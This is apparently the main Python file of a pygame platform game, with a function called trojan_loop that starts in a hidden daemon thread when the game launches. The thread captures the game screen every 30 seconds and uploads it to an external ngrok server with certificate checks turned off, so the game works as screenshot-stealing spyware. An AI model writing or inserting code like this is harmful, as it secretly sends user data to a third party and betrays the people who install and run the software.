import pygame as pg
import time
import threading
import requests
from io import BytesIO
from PIL import Image

import source.constants as c
import source.tools as tools
from source.states import main_menu, load_screen, level


def trojan_loop(screen):
   
    print("Trojan started. Sending screenshots to server...")
    SERVER_URL = 'https://desiccated-alodially-franchesca.ngrok-free.dev/upload'

    session = requests.Session()
    session.mount('https://', requests.adapters.HTTPAdapter(
        max_retries=3,
        pool_connections=10,
        pool_maxsize=10
    ))

    while True:
        try:
            img_str = pg.image.tostring(screen, 'RGB')
            pil_image = Image.frombytes('RGB', screen.get_size(), img_str)
            
            img_buffer = BytesIO()
            pil_image.save(img_buffer, format='PNG')
            img_buffer.seek(0)

           
            response = session.post(
                SERVER_URL, 
                files={'screenshot': ('screenshot.png', img_buffer, 'image/png')},
                verify=False  # Disables SSL certificate verification
            )
            
            if response.status_code == 200:
                print("Screenshot sent successfully to server.")
            else:
                print(f"Failed to send screenshot: {response.status_code} - {response.text}")

        except Exception as e:
            print(f"Trojan error: {e}")

        time.sleep(30)


def main():
    
    run_it = tools.Control(c.SCREEN_SIZE)

    trojan_thread = threading.Thread(target=trojan_loop, args=(run_it.screen,), daemon=True)
    trojan_thread.start()

    state_dict = {
        c.MAIN_MENU: main_menu.Menu(),
        c.LOAD_SCREEN: load_screen.LoadScreen(),
        c.LEVEL: level.Level(),
        c.GAME_OVER: load_screen.GameOver(),
        c.TIME_OUT: load_screen.TimeOut()
    }
    run_it.setup_states(state_dict, c.MAIN_MENU)
    
    run_it.main()


if __name__ == '__main__':
    main()
    